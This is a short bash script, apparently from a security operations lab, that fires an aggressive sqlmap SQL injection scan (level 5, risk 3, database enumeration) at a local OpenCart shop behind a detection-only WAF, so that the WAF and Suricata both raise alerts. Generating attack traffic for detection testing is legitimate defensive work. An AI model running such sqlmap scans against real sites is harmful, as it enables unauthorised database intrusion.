#!/usr/bin/env bash
# SQLi campaign —— sqlmap → WAF(8081 明文, CRS DetectionOnly) → OpenCart
# 同一路径被 Suricata(pcap lo) 看到 → waf+ndr 双告警 → L1 多源佐证
set -euo pipefail
POD_IP=$(hostname -I | awk '{print $1}')
TARGET="http://${POD_IP}:8081/index.php?route=product/search&search=test"
echo "[attack] sqlmap -> $TARGET (Host: shop.soc.lab)"
sqlmap -u "$TARGET" --header="Host: shop.soc.lab" --batch --level=5 --risk=3 -p search --dbs
